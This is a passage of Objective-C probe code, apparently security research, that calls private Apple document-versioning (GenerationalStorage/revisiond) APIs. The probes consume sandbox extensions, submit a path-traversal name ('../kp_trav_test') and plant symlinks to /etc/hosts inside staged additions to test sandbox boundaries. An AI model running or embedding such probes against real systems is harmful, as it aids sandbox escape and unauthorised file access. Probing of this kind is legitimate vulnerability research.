                                    SEL urlSel = NSSelectorFromString(@"url");
                                    NSURL *addURL = [createdAdd respondsToSelector:urlSel] ? ((NSURL *(*)(id, SEL))[createdAdd methodForSelector:urlSel])(createdAdd, urlSel) : nil;
                                    NSNumber *addSize = nil;
                                    id sbExt = nil;
                                    @try { addSize = [createdAdd valueForKey:@"size"]; } @catch (NSException *e) { (void)e; }
                                    @try { sbExt = [createdAdd valueForKey:@"sandboxExtension"]; } @catch (NSException *e) { (void)e; }
                                    struct stat addSt = {0};
                                    int addLs = addURL ? lstat(addURL.fileSystemRepresentation, &addSt) : -1;
                                    NSString *sbExtPreview = @"nil";
                                    if ([sbExt isKindOfClass:NSData.class]) {
                                        NSData *d = (NSData *)sbExt;
                                        NSMutableString *asc = [NSMutableString string];
                                        const uint8_t *b = (const uint8_t *)d.bytes;
                                        for (NSUInteger bi = 0; bi < d.length; bi++) {
                                            uint8_t c = b[bi];
                                            [asc appendFormat:@"%c", (c >= 0x20 && c < 0x7f) ? c : '.'];
                                        }
                                        sbExtPreview = [NSString stringWithFormat:@"Data(%luB:'%@')", (unsigned long)d.length, asc];
                                    } else if (sbExt) {
                                        sbExtPreview = NSStringFromClass([sbExt class]);
                                    }
                                    NSArray<NSString *> *addDirItems = addURL ? [[NSFileManager defaultManager] contentsOfDirectoryAtPath:addURL.path error:nil] : nil;
                                    [report appendFormat:@"  GS addMeta: url=%@ sz=%@ sbExt=%@ lstat=%d(uid=%u,mode=0%o,nlink=%u) children=[%@]\n",
                                     addURL ? addURL.path : @"nil", addSize ?: @"?",
                                     sbExtPreview, addLs,
                                     (unsigned)addSt.st_uid, (unsigned)addSt.st_mode, (unsigned)addSt.st_nlink,
                                     addDirItems ? [addDirItems componentsJoinedByString:@","] : @"none"];

                                    NSData *sbExtData = [sbExt isKindOfClass:NSData.class] ? (NSData *)sbExt : nil;
                                    if (sbExtData.length > 0 && addURL) {
                                        typedef int64_t (*KPSbConsumeFn)(const char *);
                                        typedef int (*KPSbReleaseFn)(int64_t);
                                        KPSbConsumeFn sbConsume = (KPSbConsumeFn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
                                        KPSbReleaseFn sbRelease = (KPSbReleaseFn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
                                        NSArray *preItems = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:addURL.path error:nil];
                                        int preR = access(addURL.fileSystemRepresentation, R_OK);
                                        int preRW = access(addURL.fileSystemRepresentation, R_OK | W_OK);
                                        NSURL *itemFile = [addURL URLByAppendingPathComponent:@"kp_item.txt"];
                                        int preFd = itemFile ? open(itemFile.fileSystemRepresentation, O_RDONLY) : -1;
                                        int preOpenErr = (preFd >= 0) ? 0 : errno;
                                        ssize_t preRd = -1;
                                        char rdBuf[16] = {0};
                                        if (preFd >= 0) {
                                            preRd = read(preFd, rdBuf, sizeof(rdBuf) - 1);
                                            close(preFd);
                                        }
                                        NSString *perUidDir = [addURL.path stringByDeletingLastPathComponent];
                                        NSString *perUidSub = [perUidDir stringByDeletingLastPathComponent];
                                        int prePerUidR = perUidSub ? access(perUidSub.fileSystemRepresentation, R_OK) : -1;
                                        int prePerUidErr = (prePerUidR == 0) ? 0 : errno;
                                        const char *extStr = (const char *)sbExtData.bytes;
                                        BOOL nulTerm = (extStr[sbExtData.length - 1] == '\0');
                                        int64_t sbHandle = (sbConsume && nulTerm) ? sbConsume(extStr) : -1;
                                        int postR = access(addURL.fileSystemRepresentation, R_OK);
                                        int postRW = access(addURL.fileSystemRepresentation, R_OK | W_OK);
                                        int postFd = itemFile ? open(itemFile.fileSystemRepresentation, O_RDONLY) : -1;
                                        int postOpenErr = (postFd >= 0) ? 0 : errno;
                                        if (postFd >= 0) close(postFd);
                                        NSArray *postItems = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:addURL.path error:nil];
                                        int perUidR = perUidSub ? access(perUidSub.fileSystemRepresentation, R_OK) : -1;
                                        int perUidErr = (perUidR == 0) ? 0 : errno;
                                        if (sbHandle >= 0 && sbRelease) sbRelease(sbHandle);
                                        [report appendFormat:@"  GS sbExtConsume: nul=%d h=%lld R=(%d->%d) RW=(%d->%d) open=(%d->%d,rd=%zd) perUidR=(%d/%d->%d/%d) items=(%lu->%lu)\n",
                                         (int)nulTerm, sbHandle, preR, postR, preRW, postRW, preOpenErr, postOpenErr, preRd,
                                         prePerUidR, prePerUidErr, perUidR, perUidErr,
                                         (unsigned long)preItems.count, (unsigned long)postItems.count];
                                    }

                                    SEL repSel = NSSelectorFromString(@"replaceDocumentWithContentsOfAddition:preservingCurrentVersionWithCreationInfo:createdAddition:error:");
                                    if ([allocStore respondsToSelector:repSel]) {
                                        NSError *repErr = nil;
                                        id preservedAdd = nil;
                                        BOOL (*rFn)(id, SEL, id, NSDictionary *, id *, NSError **) =
                                            (BOOL (*)(id, SEL, id, NSDictionary *, id *, NSError **))[allocStore methodForSelector:repSel];
                                        NSDictionary *presInfo = @{
                                            @"kGSAdditionName": @"kp_prev1",
                                            @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                        };
                                        BOOL repOk = rFn(allocStore, repSel, createdAdd, presInfo, &preservedAdd, &repErr);
                                        NSURL *presURL = (preservedAdd && [preservedAdd respondsToSelector:urlSel]) ?
                                            ((NSURL *(*)(id, SEL))[preservedAdd methodForSelector:urlSel])(preservedAdd, urlSel) : nil;
                                        [report appendFormat:@"  GS replaceDoc=%@ preserved=%@(url=%@) err=%@\n",
                                         repOk ? @"YES" : @"NO",
                                         preservedAdd ? [preservedAdd description] : @"nil",
                                         presURL ? presURL.path : @"nil",
                                         repErr ? repErr.localizedDescription : @"none"];
                                    }
                                }

                                // Check link()/symlink() sandbox boundary on app-owned files in tmp vs staging parent
                                NSString *linkSrc = [NSTemporaryDirectory() stringByAppendingPathComponent:@"kp5_link_src.txt"];
                                NSString *linkDstTmp = [NSTemporaryDirectory() stringByAppendingPathComponent:@"kp5_link_dst.txt"];
                                [@"link_test" writeToFile:linkSrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                int lnkTmp = link(linkSrc.fileSystemRepresentation, linkDstTmp.fileSystemRepresentation);
                                int lnkTmpErr = (lnkTmp == 0) ? 0 : errno;
                                unlink(linkDstTmp.fileSystemRepresentation);
                                int symTmp = symlink(linkSrc.fileSystemRepresentation, linkDstTmp.fileSystemRepresentation);
                                int symTmpErr = (symTmp == 0) ? 0 : errno;
                                unlink(linkDstTmp.fileSystemRepresentation);

                                NSString *stgLinkDst = stParent ? [stParent.path stringByAppendingPathComponent:@"kp5_stg_link"] : nil;
                                int lnkStg = stgLinkDst ? link(linkSrc.fileSystemRepresentation, stgLinkDst.fileSystemRepresentation) : -1;
                                int lnkStgErr = (lnkStg == 0) ? 0 : errno;
                                if (stgLinkDst) unlink(stgLinkDst.fileSystemRepresentation);
                                int symStg = stgLinkDst ? symlink(linkSrc.fileSystemRepresentation, stgLinkDst.fileSystemRepresentation) : -1;
                                int symStgErr = (symStg == 0) ? 0 : errno;
                                if (stgLinkDst) unlink(stgLinkDst.fileSystemRepresentation);
                                unlink(linkSrc.fileSystemRepresentation);

                                [report appendFormat:@"  GS fsLinks: tmp(link=%d/%d,sym=%d/%d) stg(link=%d/%d,sym=%d/%d)\n",
                                 lnkTmp, lnkTmpErr, symTmp, symTmpErr, lnkStg, lnkStgErr, symStg, symStgErr];

                                // Check path normalization / traversal handling in kGSAdditionName
                                NSError *stErr2 = nil;
                                NSURL *stURL2 = stFn(allocStore, stageSel, &stErr2);
                                if (stURL2) {
                                    [@"trav_probe" writeToURL:stURL2 atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                    __block NSString *travDesc = @"TIMEOUT";
                                    dispatch_semaphore_t tSem = dispatch_semaphore_create(0);
                                    NSDictionary *tInfo = @{
                                        @"kGSAdditionName": @"../kp_trav_test",
                                        @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                    };
                                    cFn(allocStore, createAddSel, stURL2, tInfo, ^(id addObj, NSError *cErr) {
                                        if (addObj) {
                                            SEL uSel = NSSelectorFromString(@"url");
                                            NSURL *u = [addObj respondsToSelector:uSel] ? ((NSURL *(*)(id, SEL))[addObj methodForSelector:uSel])(addObj, uSel) : nil;
                                            travDesc = [NSString stringWithFormat:@"OK(%@)", u ? u.path : [addObj description]];
                                        } else {
                                            travDesc = [NSString stringWithFormat:@"ERR(%@)", cErr ? cErr.localizedDescription : @"nil"];
                                        }
                                        dispatch_semaphore_signal(tSem);
                                    });
                                    dispatch_semaphore_wait(tSem, dispatch_time(DISPATCH_TIME_NOW, 1200 * NSEC_PER_MSEC));
                                    [[NSFileManager defaultManager] removeItemAtURL:stURL2 error:nil];
                                    [report appendFormat:@"  GS traversalNameProbe=%@\n", travDesc];
                                }

                                // Check how revisiond handles a staged symlink pointing to an app-owned file in tmp
                                // Test both replacing staging node (rmdir+symlink) and placing symlink inside staging dir
                                NSError *stErr3 = nil;
                                NSURL *stURL3 = stFn(allocStore, stageSel, &stErr3);
                                NSString *symTarget = [NSTemporaryDirectory() stringByAppendingPathComponent:@"kp5_sym_target.txt"];
                                [@"kp5_sym_marker_data_v10" writeToFile:symTarget atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                if (stURL3) {
                                    struct stat st3 = {0};
                                    int ls3 = lstat(stURL3.fileSystemRepresentation, &st3);
                                    if (ls3 == 0 && S_ISDIR(st3.st_mode)) {
                                        rmdir(stURL3.fileSystemRepresentation);
                                    } else if (ls3 == 0) {
                                        unlink(stURL3.fileSystemRepresentation);
                                    }
                                    int mkSym = symlink(symTarget.fileSystemRepresentation, stURL3.fileSystemRepresentation);
                                    __block NSString *symDesc = @"TIMEOUT";
                                    if (mkSym == 0) {
                                        dispatch_semaphore_t sSem = dispatch_semaphore_create(0);
                                        NSDictionary *sInfo = @{
                                            @"kGSAdditionName": @"kp_sym1",
                                            @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                        };
                                        cFn(allocStore, createAddSel, stURL3, sInfo, ^(id addObj, NSError *cErr) {
                                            if (addObj) {
                                                SEL uSel = NSSelectorFromString(@"url");
                                                NSURL *u = [addObj respondsToSelector:uSel] ? ((NSURL *(*)(id, SEL))[addObj methodForSelector:uSel])(addObj, uSel) : nil;
                                                struct stat ust = {0};
                                                int uls = u ? lstat(u.fileSystemRepresentation, &ust) : -1;
                                                NSNumber *asz = nil;
                                                @try { asz = [addObj valueForKey:@"size"]; } @catch (NSException *e) { (void)e; }
                                                NSArray *ch = (u && S_ISDIR(ust.st_mode)) ? [[NSFileManager defaultManager] contentsOfDirectoryAtPath:u.path error:nil] : nil;
                                                symDesc = [NSString stringWithFormat:@"OK(mode=0%o,sz=%@,uls=%d,ch=%@)",
                                                           (unsigned)ust.st_mode, asz ?: @"?", uls, ch ? [ch componentsJoinedByString:@","] : @"-"];
                                            } else {
                                                symDesc = [NSString stringWithFormat:@"ERR(%@)", cErr ? cErr.localizedDescription : @"nil"];
                                            }
                                            dispatch_semaphore_signal(sSem);
                                        });
                                        dispatch_semaphore_wait(sSem, dispatch_time(DISPATCH_TIME_NOW, 1200 * NSEC_PER_MSEC));
                                    } else {
                                        symDesc = [NSString stringWithFormat:@"SYMLINK_ERR(%d)", errno];
                                    }
                                    unlink(stURL3.fileSystemRepresentation);
                                    [report appendFormat:@"  GS stagedSymlinkProbe=%@\n", symDesc];
                                }

                                // Test staging with a regular file (rmdir+file) and dir+inner-symlink + readlink + replaceDoc
                                __block id regFileAdd = nil;
                                NSError *stErr4b = nil;
                                NSURL *stURL4b = stFn(allocStore, stageSel, &stErr4b);
                                if (stURL4b) {
                                    struct stat st4b = {0};
                                    if (lstat(stURL4b.fileSystemRepresentation, &st4b) == 0 && S_ISDIR(st4b.st_mode)) {
                                        rmdir(stURL4b.fileSystemRepresentation);
                                    }
                                    [@"kp_reg_file_v12" writeToURL:stURL4b atomically:NO encoding:NSUTF8StringEncoding error:nil];
                                    __block NSString *regDesc = @"TIMEOUT";
                                    dispatch_semaphore_t rfSem = dispatch_semaphore_create(0);
                                    NSDictionary *rfInfo = @{
                                        @"kGSAdditionName": @"kp_regfile",
                                        @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                    };
                                    cFn(allocStore, createAddSel, stURL4b, rfInfo, ^(id addObj, NSError *cErr) {
                                        regFileAdd = addObj;
                                        if (addObj) {
                                            SEL uSel = NSSelectorFromString(@"url");
                                            NSURL *u = [addObj respondsToSelector:uSel] ? ((NSURL *(*)(id, SEL))[addObj methodForSelector:uSel])(addObj, uSel) : nil;
                                            struct stat ust = {0};
                                            int uls = u ? lstat(u.fileSystemRepresentation, &ust) : -1;
                                            regDesc = [NSString stringWithFormat:@"OK(ls=%d,mode=0%o,sz=%lld)", uls, (unsigned)ust.st_mode, (long long)ust.st_size];
                                        } else {
                                            regDesc = [NSString stringWithFormat:@"ERR(%@)", cErr ? cErr.localizedDescription : @"nil"];
                                        }
                                        dispatch_semaphore_signal(rfSem);
                                    });
                                    dispatch_semaphore_wait(rfSem, dispatch_time(DISPATCH_TIME_NOW, 1200 * NSEC_PER_MSEC));
                                    [[NSFileManager defaultManager] removeItemAtURL:stURL4b error:nil];
                                    [report appendFormat:@"  GS stagedRegFileProbe=%@\n", regDesc];
                                }

                                NSError *stErr4 = nil;
                                NSURL *stURL4 = stFn(allocStore, stageSel, &stErr4);
                                if (stURL4) {
                                    struct stat st4 = {0};
                                    if (lstat(stURL4.fileSystemRepresentation, &st4) == 0 && S_ISDIR(st4.st_mode)) {
                                        NSURL *innerSym = [stURL4 URLByAppendingPathComponent:@"inner_sym.txt"];
                                        NSURL *extSym = [stURL4 URLByAppendingPathComponent:@"ext_sym.txt"];
                                        int mkInner = symlink(symTarget.fileSystemRepresentation, innerSym.fileSystemRepresentation);
                                        int mkExt = symlink("/etc/hosts", extSym.fileSystemRepresentation);
                                        __block NSString *inSymDesc = @"TIMEOUT";
                                        __block id symDirAdd = nil;
                                        if (mkInner == 0) {
                                            dispatch_semaphore_t isSem = dispatch_semaphore_create(0);
                                            NSDictionary *isInfo = @{
                                                @"kGSAdditionName": @"kp_sym_dir",
                                                @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                            };
                                            cFn(allocStore, createAddSel, stURL4, isInfo, ^(id addObj, NSError *cErr) {
                                                symDirAdd = addObj;
                                                if (addObj) {
                                                    SEL uSel = NSSelectorFromString(@"url");
                                                    NSURL *u = [addObj respondsToSelector:uSel] ? ((NSURL *(*)(id, SEL))[addObj methodForSelector:uSel])(addObj, uSel) : nil;
                                                    NSURL *dstSym = [u URLByAppendingPathComponent:@"inner_sym.txt"];
                                                    NSURL *dstExt = [u URLByAppendingPathComponent:@"ext_sym.txt"];
                                                    struct stat dstSt = {0}, extSt = {0};
                                                    int dls = dstSym ? lstat(dstSym.fileSystemRepresentation, &dstSt) : -1;
                                                    int els = dstExt ? lstat(dstExt.fileSystemRepresentation, &extSt) : -1;
                                                    char rlBuf[256] = {0};
                                                    ssize_t rlLen = dstExt ? readlink(dstExt.fileSystemRepresentation, rlBuf, sizeof(rlBuf) - 1) : -1;
                                                    if (rlLen >= 0) rlBuf[rlLen] = '\0';
                                                    inSymDesc = [NSString stringWithFormat:@"OK(inner_ls=%d,mode=0%o,sz=%lld | ext_ls=%d,ext_mode=0%o,readlink=%s)",
                                                                 dls, (unsigned)dstSt.st_mode, (long long)dstSt.st_size,
                                                                 els, (unsigned)extSt.st_mode, rlLen >= 0 ? rlBuf : "err"];
                                                } else {
                                                    inSymDesc = [NSString stringWithFormat:@"ERR(%@)", cErr ? cErr.localizedDescription : @"nil"];
                                                }
                                                dispatch_semaphore_signal(isSem);
                                            });
                                            dispatch_semaphore_wait(isSem, dispatch_time(DISPATCH_TIME_NOW, 1200 * NSEC_PER_MSEC));
                                        } else {
                                            inSymDesc = [NSString stringWithFormat:@"SYMLINK_ERR(%d)", errno];
                                        }
                                        [report appendFormat:@"  GS dirInnerSymlinkProbe=%@ (mkExt=%d)\n", inSymDesc, mkExt];

                                        // Check replaceDocumentWithContentsOfAddition using the addition holding symlinks
                                        SEL repSel2 = NSSelectorFromString(@"replaceDocumentWithContentsOfAddition:preservingCurrentVersionWithCreationInfo:createdAddition:error:");
                                        if (symDirAdd && [allocStore respondsToSelector:repSel2]) {
                                            NSError *rep2Err = nil;
                                            id pres2 = nil;
                                            BOOL (*r2Fn)(id, SEL, id, NSDictionary *, id *, NSError **) =
                                                (BOOL (*)(id, SEL, id, NSDictionary *, id *, NSError **))[allocStore methodForSelector:repSel2];
                                            NSDictionary *p2Info = @{
                                                @"kGSAdditionName": @"kp_prev_sym",
                                                @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                            };
                                            BOOL r2Ok = r2Fn(allocStore, repSel2, symDirAdd, p2Info, &pres2, &rep2Err);
                                            struct stat docAfter = {0};
                                            int docLs = lstat(probeFile.fileSystemRepresentation, &docAfter);
                                            int docErr = (docLs == 0) ? 0 : errno;
                                            NSURL *pres2URL = (pres2 && [pres2 respondsToSelector:NSSelectorFromString(@"url")]) ?
                                                ((NSURL *(*)(id, SEL))[pres2 methodForSelector:NSSelectorFromString(@"url")])(pres2, NSSelectorFromString(@"url")) : nil;
                                            NSArray *tmpProbeMatches = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:NSTemporaryDirectory() error:nil];
                                            NSMutableArray<NSString *> *gsTmpLeft = [NSMutableArray array];
                                            for (NSString *fn in tmpProbeMatches) {
                                                if ([fn containsString:@"kp5_gs_probe"]) {
                                                    NSString *fp = [NSTemporaryDirectory() stringByAppendingPathComponent:fn];
                                                    struct stat fst = {0};
                                                    int fls = lstat(fp.fileSystemRepresentation, &fst);
                                                    NSString *subDesc = @"";
                                                    if (fls == 0 && S_ISDIR(fst.st_mode)) {
                                                        NSArray *subItems = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:fp error:nil];
                                                        NSMutableArray<NSString *> *subParts = [NSMutableArray array];
                                                        for (NSString *sn in subItems) {
                                                            NSString *sp = [fp stringByAppendingPathComponent:sn];
                                                            struct stat sst = {0};
                                                            int sls = lstat(sp.fileSystemRepresentation, &sst);
                                                            char srl[128] = {0};
                                                            ssize_t srlLen = S_ISLNK(sst.st_mode) ? readlink(sp.fileSystemRepresentation, srl, sizeof(srl) - 1) : -1;
                                                            if (srlLen >= 0) srl[srlLen] = '\0';
                                                            [subParts addObject:[NSString stringWithFormat:@"%@(%d,0%o%s%s)", sn, sls, (unsigned)sst.st_mode, srlLen >= 0 ? "->" : "", srlLen >= 0 ? srl : ""]];
                                                        }
                                                        subDesc = [NSString stringWithFormat:@",sub=[%@]", [subParts componentsJoinedByString:@","]];
                                                    }
                                                    [gsTmpLeft addObject:[NSString stringWithFormat:@"%@(ls=%d,m=0%o,sz=%lld%@)", fn, fls, (unsigned)fst.st_mode, (long long)fst.st_size, subDesc]];
                                                }
                                            }
                                            struct stat p2St = {0};
                                            int p2Ls = pres2URL ? lstat(pres2URL.fileSystemRepresentation, &p2St) : -1;
                                            NSArray *p2Ch = (pres2URL && S_ISDIR(p2St.st_mode)) ? [[NSFileManager defaultManager] contentsOfDirectoryAtPath:pres2URL.path error:nil] : nil;
                                            NSArray *docCh = S_ISDIR(docAfter.st_mode) ? [[NSFileManager defaultManager] contentsOfDirectoryAtPath:probeFile.path error:nil] : nil;
                                            NSURL *docExtSym = S_ISDIR(docAfter.st_mode) ? [probeFile URLByAppendingPathComponent:@"ext_sym.txt"] : nil;
                                            struct stat des = {0};
                                            int dels = docExtSym ? lstat(docExtSym.fileSystemRepresentation, &des) : -1;
                                            char drl[256] = {0};
                                            ssize_t drlLen = docExtSym ? readlink(docExtSym.fileSystemRepresentation, drl, sizeof(drl) - 1) : -1;
                                            if (drlLen >= 0) drl[drlLen] = '\0';
                                            [report appendFormat:@"  GS replaceWithSymDir=%@ err=%@ docLs=%d(e=%d,mode=0%o,ch=[%@],extLs=%d,extMode=0%o,rl=%s) pres2=%@(ls=%d,m=0%o,ch=[%@]) tmpLeft=[%@]\n",
                                             r2Ok ? @"YES" : @"NO", rep2Err ? rep2Err.localizedDescription : @"none",
                                             docLs, docErr, (unsigned)docAfter.st_mode, docCh ? [docCh componentsJoinedByString:@","] : @"-",
                                             dels, (unsigned)des.st_mode, drlLen >= 0 ? drl : "err",
                                             pres2URL ? pres2URL.path : @"nil", p2Ls, (unsigned)p2St.st_mode, p2Ch ? [p2Ch componentsJoinedByString:@","] : @"-",
                                             [gsTmpLeft componentsJoinedByString:@","]];

                                            NSURL *probeFile2 = [NSURL fileURLWithPath:[NSTemporaryDirectory() stringByAppendingPathComponent:@"kp5_gs_probe2.txt"]];
                                            [@"gs_probe2" writeToURL:probeFile2 atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                            id alloc2 = pfn(mgr, permSel, probeFile2, YES, nil);
                                            if (alloc2) {
                                                NSError *stErr2b = nil;
                                                NSURL *stURL2b = stFn(alloc2, stageSel, &stErr2b);
                                                __block id regFileAdd2 = nil;
                                                if (stURL2b) {
                                                    struct stat st2b = {0};
                                                    if (lstat(stURL2b.fileSystemRepresentation, &st2b) == 0 && S_ISDIR(st2b.st_mode)) {
                                                        rmdir(stURL2b.fileSystemRepresentation);
                                                    }
                                                    [@"kp_reg_file_v16" writeToURL:stURL2b atomically:NO encoding:NSUTF8StringEncoding error:nil];
                                                    dispatch_semaphore_t rf2Sem = dispatch_semaphore_create(0);
                                                    NSDictionary *rf2Info = @{
                                                        @"kGSAdditionName": @"kp_regfile2",
                                                        @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                                    };
                                                    cFn(alloc2, createAddSel, stURL2b, rf2Info, ^(id addObj, NSError *cErr) {
                                                        (void)cErr;
                                                        regFileAdd2 = addObj;
                                                        dispatch_semaphore_signal(rf2Sem);
                                                    });
                                                    dispatch_semaphore_wait(rf2Sem, dispatch_time(DISPATCH_TIME_NOW, 1200 * NSEC_PER_MSEC));
                                                    [[NSFileManager defaultManager] removeItemAtURL:stURL2b error:nil];
                                                }
                                                if (regFileAdd2) {
                                                    NSError *r3Err = nil;
                                                    id pres3 = nil;
                                                    BOOL r3Ok = r2Fn(alloc2, repSel2, regFileAdd2, @{@"kGSAdditionName": @"kp_prev_reg", @"kGSAdditionNameSpace": @"com.apple.documentversions"}, &pres3, &r3Err);
                                                    struct stat d2St = {0}, d2NoExtSt = {0};
                                                    int d2Ls = lstat(probeFile2.fileSystemRepresentation, &d2St);
                                                    NSURL *probe2NoExt = [NSURL fileURLWithPath:[NSTemporaryDirectory() stringByAppendingPathComponent:@"kp5_gs_probe2"]];
                                                    int d2NoExtLs = lstat(probe2NoExt.fileSystemRepresentation, &d2NoExtSt);
                                                    NSString *d2Body = (d2Ls == 0) ? [NSString stringWithContentsOfURL:probeFile2 encoding:NSUTF8StringEncoding error:nil] :
                                                                       ((d2NoExtLs == 0 && S_ISREG(d2NoExtSt.st_mode)) ? [NSString stringWithContentsOfURL:probe2NoExt encoding:NSUTF8StringEncoding error:nil] : nil);
                                                    NSURL *docUrl2 = nil;
                                                    SEL docUrlSel = NSSelectorFromString(@"documentURL");
                                                    if ([alloc2 respondsToSelector:docUrlSel]) {
                                                        docUrl2 = ((NSURL *(*)(id, SEL))[alloc2 methodForSelector:docUrlSel])(alloc2, docUrlSel);
                                                    }
                                                    [report appendFormat:@"  GS replaceWithRegFile=%@ err=%@ doc2Ls=%d noExtLs=%d(m=0%o,uid=%u,sz=%lld,body=%@) docURL=%@\n",
                                                     r3Ok ? @"YES" : @"NO", r3Err ? r3Err.localizedDescription : @"none",
                                                     d2Ls, d2NoExtLs, (unsigned)d2NoExtSt.st_mode, (unsigned)d2NoExtSt.st_uid, (long long)d2NoExtSt.st_size,
                                                     d2Body ?: @"-", docUrl2 ? docUrl2.lastPathComponent : @"nil"];
                                                    [[NSFileManager defaultManager] removeItemAtURL:probe2NoExt error:nil];
                                                }
                                                // Also test replaceDocumentWithContentsOfItemAtURL on a regular file keeping .txt name
                                                NSURL *probeFile3 = [NSURL fileURLWithPath:[NSTemporaryDirectory() stringByAppendingPathComponent:@"kp5_gs_probe3.txt"]];
                                                [@"gs_probe3_orig" writeToURL:probeFile3 atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                NSURL *repSrc3 = [NSURL fileURLWithPath:[NSTemporaryDirectory() stringByAppendingPathComponent:@"kp5_gs_rep3.txt"]];
                                                [@"gs_probe3_new" writeToURL:repSrc3 atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                id alloc3 = pfn(mgr, permSel, probeFile3, YES, nil);
                                                SEL repItemSel = NSSelectorFromString(@"replaceDocumentWithContentsOfItemAtURL:preservingCurrentVersionWithCreationInfo:createdAddition:error:");
                                                if (alloc3 && [alloc3 respondsToSelector:repItemSel]) {
                                                    NSError *riErr = nil; id pres4 = nil;
                                                    BOOL (*riFn)(id, SEL, NSURL *, NSDictionary *, id *, NSError **) =
                                                        (BOOL (*)(id, SEL, NSURL *, NSDictionary *, id *, NSError **))[alloc3 methodForSelector:repItemSel];
                                                    BOOL riOk = riFn(alloc3, repItemSel, repSrc3, @{@"kGSAdditionName": @"kp_prev3.txt", @"kGSAdditionNameSpace": @"com.apple.documentversions"}, &pres4, &riErr);
                                                    struct stat d3St = {0};
                                                    int d3Ls = lstat(probeFile3.fileSystemRepresentation, &d3St);
                                                    NSString *d3Body = (d3Ls == 0) ? [NSString stringWithContentsOfURL:probeFile3 encoding:NSUTF8StringEncoding error:nil] : nil;
                                                    [report appendFormat:@"  GS replaceWithItemURL=%@ err=%@ doc3Ls=%d(m=0%o,sz=%lld,body=%@)\n",
                                                     riOk ? @"YES" : @"NO", riErr ? riErr.localizedDescription : @"none",
                                                     d3Ls, (unsigned)d3St.st_mode, (long long)d3St.st_size, d3Body ?: @"-"];
                                                }
                                                [[NSFileManager defaultManager] removeItemAtURL:probeFile3 error:nil];
                                                [[NSFileManager defaultManager] removeItemAtURL:repSrc3 error:nil];
                                                [[NSFileManager defaultManager] removeItemAtURL:probeFile2 error:nil];
                                            }
                                            (void)regFileAdd;
                                        }
                                    }
                                    [[NSFileManager defaultManager] removeItemAtURL:stURL4 error:nil];
                                }

                                // Test prepareAdditionCreationWithItemAtURL:byMoving:YES on a dir containing a symlink
                                SEL prepSel = NSSelectorFromString(@"prepareAdditionCreationWithItemAtURL:byMoving:creationInfo:error:");
                                if ([allocStore respondsToSelector:prepSel]) {
                                    NSError *prepErr = nil;
                                    NSURL *(*prepFn)(id, SEL, NSURL *, BOOL, NSDictionary *, NSError **) =
                                        (NSURL *(*)(id, SEL, NSURL *, BOOL, NSDictionary *, NSError **))[allocStore methodForSelector:prepSel];
                                    NSDictionary *pInfo = @{
                                        @"kGSAdditionName": @"kp_prep1",
                                        @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                    };
                                    NSURL *prepURL = prepFn(allocStore, prepSel, [NSURL fileURLWithPath:symTarget], NO, pInfo, &prepErr);
                                    [report appendFormat:@"  GS prepareAddition(copy)=%@ err=%@\n",
                                     prepURL ? prepURL.path : @"nil", prepErr ? prepErr.localizedDescription : @"none"];
                                    if (prepURL) [[NSFileManager defaultManager] removeItemAtURL:prepURL error:nil];

                                    NSString *moveDir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"kp5_move_sym_dir"];
                                    [[NSFileManager defaultManager] removeItemAtPath:moveDir error:nil];
                                    [[NSFileManager defaultManager] createDirectoryAtPath:moveDir withIntermediateDirectories:YES attributes:nil error:nil];
                                    NSString *moveSym = [moveDir stringByAppendingPathComponent:@"m_ext_sym.txt"];
                                    symlink("/etc/hosts", moveSym.fileSystemRepresentation);
                                    NSError *prepMoveErr = nil;
                                    NSDictionary *pmInfo = @{
                                        @"kGSAdditionName": @"kp_prep_mv",
                                        @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                    };
                                    NSURL *prepMoveURL = prepFn(allocStore, prepSel, [NSURL fileURLWithPath:moveDir isDirectory:YES], YES, pmInfo, &prepMoveErr);
                                    struct stat pmSt = {0};
                                    int pmLs = prepMoveURL ? lstat([prepMoveURL URLByAppendingPathComponent:@"m_ext_sym.txt"].fileSystemRepresentation, &pmSt) : -1;
                                    __block NSString *pmCreateDesc = @"SKIP";
                                    if (prepMoveURL) {
                                        dispatch_semaphore_t pmSem = dispatch_semaphore_create(0);
                                        cFn(allocStore, createAddSel, prepMoveURL, pmInfo, ^(id addObj, NSError *cErr) {
                                            if (addObj) {
                                                SEL uSel = NSSelectorFromString(@"url");
                                                NSURL *u = [addObj respondsToSelector:uSel] ? ((NSURL *(*)(id, SEL))[addObj methodForSelector:uSel])(addObj, uSel) : nil;
                                                struct stat ust = {0};
                                                int uls = u ? lstat([u URLByAppendingPathComponent:@"m_ext_sym.txt"].fileSystemRepresentation, &ust) : -1;
                                                pmCreateDesc = [NSString stringWithFormat:@"OK(path=%@,symLs=%d,mode=0%o)", u ? u.path : @"nil", uls, (unsigned)ust.st_mode];
                                            } else {
                                                pmCreateDesc = [NSString stringWithFormat:@"ERR(%@)", cErr ? cErr.localizedDescription : @"nil"];
                                            }
                                            dispatch_semaphore_signal(pmSem);
                                        });
                                        dispatch_semaphore_wait(pmSem, dispatch_time(DISPATCH_TIME_NOW, 1200 * NSEC_PER_MSEC));
                                    }
                                    [report appendFormat:@"  GS prepareAddition(moveDirSym)=%@ err=%@ symLs=%d(mode=0%o) create=%@\n",
                                     prepMoveURL ? prepMoveURL.path : @"nil", prepMoveErr ? prepMoveErr.localizedDescription : @"none",
                                     pmLs, (unsigned)pmSt.st_mode, pmCreateDesc];
                                    if (prepMoveURL) [[NSFileManager defaultManager] removeItemAtURL:prepMoveURL error:nil];
                                    [[NSFileManager defaultManager] removeItemAtPath:moveDir error:nil];
                                }
